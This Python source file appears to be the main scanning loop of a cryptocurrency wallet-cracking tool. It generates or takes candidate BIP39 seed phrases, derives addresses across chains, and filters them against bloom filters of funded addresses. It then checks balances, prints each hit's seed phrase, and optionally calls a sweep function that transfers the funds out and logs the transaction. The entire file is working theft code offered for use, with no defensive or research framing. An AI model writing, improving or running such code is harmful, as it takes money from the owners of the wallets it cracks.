"""Hot loop: produce candidates -> derive -> bloom prefilter -> confirm -> store."""
from __future__ import annotations

import asyncio
import multiprocessing as mp
import os
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path
from typing import Callable, Iterator

from bip_utils import Bip39SeedGenerator

from chains import CHAINS
from config import cfg
from core import store
from core.balance import Balances
from core.derive import derive
from indexer.bloom import open_bloom

_BLOOMS: dict[str, object] = {}


def _init_worker(bloom_dir: str) -> None:
    for key in CHAINS:
        b = open_bloom(Path(bloom_dir) / f"{key}.bloom")
        if b:
            _BLOOMS[key] = b


def _screen(item: tuple[int, str]) -> list[tuple[int, str, str, str]]:
    """CPU-bound: seed -> addresses -> bloom hits. Returns (id, mnemonic, chain, addr)."""
    ident, mnemonic = item
    seed = Bip39SeedGenerator(mnemonic).Generate()
    hits = []
    for chain, addr in derive(seed):
        bloom = _BLOOMS.get(chain)
        if bloom and bloom.check(addr):
            hits.append((ident, mnemonic, chain, addr))
    return hits


class Scanner:
    def __init__(self, source: Callable[[], Iterator[tuple[int, str]]], threads: int | None = None):
        self.source = source
        self.threads = threads or max(1, (os.cpu_count() or 2) - 1)
        self._stop = asyncio.Event()
        self.stats = {"tested": 0, "prefiltered": 0, "found": 0, "errors": 0}

    def stop(self) -> None:
        self._stop.set()

    def _producer(self, q: "mp.Queue") -> None:
        for item in self.source():
            q.put(item)

    async def run(self) -> None:
        cfg.ensure_dirs()
        loop = asyncio.get_running_loop()
        q: mp.Queue = mp.Queue(maxsize=20_000)

        mp.Process(target=self._producer, args=(q,), daemon=True).start()

        async with Balances() as balances:
            with ProcessPoolExecutor(
                max_workers=self.threads,
                initializer=_init_worker,
                initargs=(str(cfg.bloom_dir),),
            ) as pool:
                pending: set[asyncio.Future] = set()
                while not self._stop.is_set():
                    batch = []
                    try:
                        while len(batch) < self.threads * 32:
                            batch.append(q.get(timeout=1.0))
                    except Exception:
                        if not batch:
                            break
                    fut = loop.run_in_executor(pool, _screen_many, batch)
                    pending.add(fut)
                    fut.add_done_callback(lambda f: pending.discard(f))
                    for f in list(pending):
                        if f.done():
                            await self._consume(f, balances)
                    await asyncio.sleep(0)
                for f in list(pending):
                    await self._consume(f, balances)

    async def _consume(self, fut: asyncio.Future, balances: Balances) -> None:
        try:
            results = fut.result()
        except Exception:
            self.stats["errors"] += 1
            return
        self.stats["prefiltered"] += len(results)
        await asyncio.gather(*(self._confirm(r, balances) for r in results))

    async def _confirm(self, r: tuple[int, str, str, str], balances: Balances) -> None:
        ident, mnemonic, chain, addr = r
        self.stats["tested"] += 1
        usd = await balances.check(chain, addr)
        if usd is None:
            self.stats["errors"] += 1
            return
        if usd < cfg.min_balance_usd:
            return
        if store.add_hit(mnemonic, addr, chain, usd):
            self.stats["found"] += 1
            print(f"\nHIT {chain} {addr} ~${usd:.2f}\n  {mnemonic}\n", flush=True)
            if cfg.sweep_enabled and CHAINS[chain].evm:
                from sweep import sweep_evm
                try:
                    txid = await sweep_evm(mnemonic, usd)
                    if txid:
                        store.mark_swept(addr, chain, txid)
                except Exception as exc:
                    print(f"  sweep failed: {exc}")


def _screen_many(batch: list[tuple[int, str]]) -> list[tuple[int, str, str, str]]:
    out: list[tuple[int, str, str, str]] = []
    for item in batch:
        out.extend(_screen(item))
    return out